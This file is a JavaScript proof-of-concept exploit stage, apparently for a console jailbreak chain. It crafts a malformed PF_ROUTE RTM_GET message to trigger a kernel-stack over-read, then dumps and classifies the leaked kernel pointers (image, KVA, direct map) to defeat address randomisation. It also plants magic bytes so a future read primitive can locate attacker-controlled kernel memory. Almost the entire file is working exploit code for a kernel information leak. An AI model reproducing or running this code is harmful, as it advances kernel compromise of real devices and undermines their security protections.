// F12 slot-map capture: re-trigger the PF_ROUTE RTM_GET kernel-stack over-read and dump the leaked
// 0x100-byte window as a qword table keyed by AUTHOR-RELATIVE offset (author+0xXX), classifying each
// as IMAGE/KVA/DMAP. This is the correlation key for the offline frame-anatomy agents: they map each
// author+0xXX slot to a kernel source/object; this probe tells us which slots actually hold
// DMAP/KVA pointers on THIS console. Unique magic is stamped into our DST + GENMASK sockaddrs so a
// leaked pointer that references the kernel copy of our message (controlled content = the linchpin)
// can later be confirmed by reading our magic back once a read primitive exists.
// DMAP_base this boot = 0xffffd89d00000000. Read-only (no kernel writes). Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const AF_ROUTE = 17;
const SOCK_RAW = 3;
const RTM_VERSION = 5;
const RTM_GET = 4;
const RTA_DST = 0x1;
const RTA_GENMASK = 0x8;
const RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98;
const RTM_SEQ_MAGIC = 0x13371337;
const MSG_DONTWAIT = 0x80;
const SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4;
const SYS_RECVFROM = 0x1d;
const SYS_SETSOCKOPT = 0x69;
const SYS_SOCKET = 0x61;
const SYS_NANOSLEEP = 0xf0;
const DMAP_BASE = 0xffffd89d00000000n;
// SOL_SOCKET (0xffff) is a core.js global.

// Recognizable magic for later cross-matching: if a leaked ptr -> our DST, reading that VA yields
// DST_MAGIC in sin_zero; -> our GENMASK yields GM_MAGIC. (Low byte of DST stays 0x10/AF_INET so the
// 127/8 lookup still succeeds; magic goes in the otherwise-zero tail.)
const DST_MAGIC = [0xde, 0xc0, 0xad, 0xde];   // bytes at dst+0x08..0x0b
const GM_MAGIC = [0xfe, 0xca, 0xfe, 0xca];    // bytes at genmask+0x04..0x07

let leak_state = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const dst_off = RTM_HDR;
  const genmask_off = dst_off + 0x10;
  const author_off = genmask_off + 0x100;
  const author_len = 0xff;
  const msglen = author_off + 0x100;
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);

  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION);
  write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR);
  write32(msg + 0x14, RTM_SEQ_MAGIC);

  write8(msg + dst_off + 0x00, 0x10);
  write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f);
  for (let i = 0; i < 4; i++) write8(msg + dst_off + 0x08 + i, DST_MAGIC[i]);

  write8(msg + genmask_off + 0x00, 0xff);
  for (let i = 0; i < 4; i++) write8(msg + genmask_off + 0x04 + i, GM_MAGIC[i]);

  write8(msg + author_off + 0x00, author_len);
  write8(msg + author_off + 0x01, AF_INET6);

  const reply_cap = 0x800;
  const reply = malloc(reply_cap);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts + 0, 0n); write64(ts + 8, 10000000n);

  leak_state = { backing, reply_off: reply - backing, reply_cap, msglen };

  const sock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]); sock.socket = true;
  const opt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]); opt.fd = true;
  const wr = poc_syscall(SYS_WRITE, [0, msg, msglen]); wr.fd = true;
  const nap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd = poc_syscall(SYS_RECVFROM, [0, reply, reply_cap, MSG_DONTWAIT, 0, 0]); rd.fd = true;
  return [sock, opt, wr, nap, rd];
}

function poc_main() {
  if (!leak_state) { beacon('F12S', 'state missing'); flush_beacons(); return; }
  const s = leak_state;
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(1), opt = slot(2), wrote = slot(3), got = slot(5);
  beacon('F12S', `fd=${fd} setsockopt=${opt} write=${wrote} recv=${got} (want write=0x${s.msglen.toString(16)})`);
  flush_beacons();
  if (got <= 0) { beacon('F12S', `VERDICT no reply (recv=${got}) — over-read did not fire; retry.`); flush_beacons(); return; }

  const len = Math.min(got, s.reply_cap);
  const b = new Uint8Array(len);
  for (let i = 0; i < len; i++) b[i] = stage_view.getUint8(s.reply_off + i);

  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  if (author < 0) { beacon('F12S', 'AUTHOR sockaddr not found'); flush_beacons(); return; }
  beacon('F12S', `author@reply+0x${author.toString(16)} replen=${len}`);
  flush_beacons();

  const readq = (o) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(b[o + k] | 0); return v; };
  const classify = (V) => {
    if (V >= 0xffffffff80000000n) return 'IMAGE';
    if (V >= 0xfffffe0000000000n) return 'KVA';
    if (V >= 0xffff800000000000n) return 'DMAP';
    return '';
  };

  // Full qword table keyed by author-relative offset, for offline correlation.
  let nI = 0, nK = 0, nD = 0;
  for (let ao = 0x18; ao < 0x100; ao += 8) {
    const o = author + ao;
    if (o + 8 > len) break;
    const V = readq(o);
    const c = classify(V);
    if (!c) continue;
    if (c === 'IMAGE') nI++; else if (c === 'KVA') nK++; else nD++;
    const extra = c === 'DMAP' ? ` phys=0x${(V - DMAP_BASE).toString(16)}` : '';
    beacon('F12S', `slot author+0x${ao.toString(16)} ${c} 0x${V.toString(16)}${extra}`);
  }
  flush_beacons();
  beacon('F12S', `counts image=${nI} kva=${nK} dmap=${nD}`);
  flush_beacons();

  // Raw window dump (author+0x18..0xf8) so offline analysis sees sub-qword structure too.
  const hexq = (o) => { let s2 = ''; for (let k = 7; k >= 0; k--) s2 += (b[o + k] | 0).toString(16).padStart(2, '0'); return s2; };
  for (let ao = 0x18; ao < 0x100; ao += 8) {
    const o = author + ao; if (o + 8 > len) break;
    beacon('F12S', `raw author+0x${ao.toString(16)}=0x${hexq(o)}`);
  }
  flush_beacons();
  beacon('F12S', `VERDICT slots dumped. Correlate author+0xXX with offline frame map; a DMAP/KVA slot pointing at our message buffer (DST_MAGIC dead/cafe / GM_MAGIC cafecafe) = controlled-content VA. Stamped DST+0x8=deadc0de GM+0x4=cafecafe in the kernel msg copy.`);
  flush_beacons();
}
